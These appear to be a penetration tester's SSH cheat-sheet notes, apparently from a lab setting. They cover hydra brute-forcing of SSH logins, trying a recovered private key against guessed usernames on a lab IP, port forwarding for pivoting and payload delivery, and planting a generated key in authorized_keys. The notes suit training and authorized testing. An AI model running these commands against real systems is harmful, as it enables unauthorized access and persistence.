

for hydra use -s 2222, if on different port
```
hydra -L users.txt -P passwords.txt ssh://TARGET_IP -t 4
```
---

**Pro Tip:** Sometimes keys require **chmod 600 id_rsa** before use.
## **`-L <local_port>:<target_ip>:<target_port>` — Local Port Forwarding**

- **Why:** Access internal services from your local machine through SSH.
    
- **Use:**
    
    
    `ssh -L 8080:127.0.0.1:80 user@target # Then visit localhost:8080`
    
- **When:**
    
    - Pivoting to internal-only web apps
        
    - Reaching MySQL, RDP, etc., behind a firewall

## **`-R <remote_port>:<local_ip>:<local_port>` — Remote Port Forwarding**

- **Why:** Expose **your** local machine’s port to the target.
    
- **Use:**
    
    `ssh -R 4444:127.0.0.1:4444 user@target`
    
- **When:**
    
    - Let the target pull payloads from you.
        
    - Bind a listener on your machine.
### 🔐 Step 1: Save the Key 


Save it to a file (if not already):



```bash
nano id_rsa
# Paste the entire private key here, then save (Ctrl+O, Enter, Ctrl+X)
```


Fix permissions (very important):



```bash
chmod 600 id_rsa
```



---



### 🔎 Step 2: Identify the User 

You might already have usernames (`dave`, `zoe`, etc.), or you can test if the key works with one:


```bash
ssh -i id_rsa dave@192.168.233.95
```


Try different users if needed:



```bash
ssh -i id_rsa zoe@192.168.233.95
```


If unsure, brute usernames with:



```bash
for user in dave zoe smith tim; do
  ssh -i id_rsa $user@192.168.233.95 -o StrictHostKeyChecking=no -o ConnectTimeout=3 exit && echo "[+] Valid: $user"
done
```



**Create SSH-Keypair
```
kali@kali:~$ ssh-keygen
Generating public/private rsa key pair.
Enter file in which to save the key (/home/kali/.ssh/id_rsa): fileup
Enter passphrase (empty for no passphrase): 
Enter same passphrase again: 
Your identification has been saved in fileup
Your public key has been saved in fileup.pub
...

kali@kali:~$ cat fileup.pub > authorized_keys
```

